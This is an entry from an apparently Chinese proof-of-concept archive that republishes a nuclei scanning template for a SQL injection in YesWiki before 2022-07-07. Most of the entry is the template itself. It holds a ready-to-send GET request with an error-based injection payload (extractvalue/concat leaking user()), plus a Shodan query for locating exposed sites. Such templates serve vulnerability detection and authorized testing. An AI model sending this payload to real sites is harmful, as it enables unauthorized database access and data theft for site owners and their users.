---
title: 'yeswiki-sql: YesWiki <2022-07-07 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: yeswiki
product: YesWiki
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/yeswiki-sql.yaml
biupoc_url: https://poc.biu.life/ti/Bj6q_0mxXVGIfhbL53Nv_eQHOWut3za4ZOI3XUYYkk-zJGhW7R_qDcwlXCdd-dUwl4jw1RO1RKSfTVm-9qhdedhwoWeR
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/yeswiki-sql.yaml
- https://s4e.io/tools/yeswiki-sql-injection
---

# yeswiki-sql: YesWiki <2022-07-07 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Bj6q_0mxXVGIfhbL53Nv_eQHOWut3za4ZOI3XUYYkk-zJGhW7R_qDcwlXCdd-dUwl4jw1RO1RKSfTVm-9qhdedhwoWeR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：YesWiki
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

YesWiki before 2022-07-07 contains a SQL injection vulnerability via the id parameter in the AccueiL URL. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: yeswiki-sql

info:
  name: YesWiki <2022-07-07 - SQL Injection
  author: arafatansari
  severity: critical
  description: |
    YesWiki before 2022-07-07 contains a SQL injection vulnerability via the id parameter in the AccueiL URL. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://huntr.dev/bounties/32e27955-376a-48fe-9984-87dd77e24985
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
    cpe: cpe:2.3:a:yeswiki:cercopitheque:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"yeswiki"
    product: cercopitheque
    vendor: yeswiki
  tags: yeswiki,sqli,huntr,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - '{{BaseURL}}/?PagePrincipale/rss&id=1%27+and+extractvalue(0x0a,concat(0x0a,(select+concat_ws(0x207c20,md5({{num}}),1,user()))))--+-'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'c8c605999f3d8352d7bb792cf3f'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100c25630645198a1003e497f0393dad5b2cd14dc53d96932391cf543297f752d2d0221009b6c3191d85ea0bbb3c8b74382829c64bbbb9a4c8cae26d492ebccd320e2fb8c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yeswiki-sql-yeswiki-2022-07-07-sql-injection.yaml`](../../pocs/2025/2025_yeswiki-sql-yeswiki-2022-07-07-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/yeswiki-sql.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/yeswiki-sql.yaml
- https://s4e.io/tools/yeswiki-sql-injection
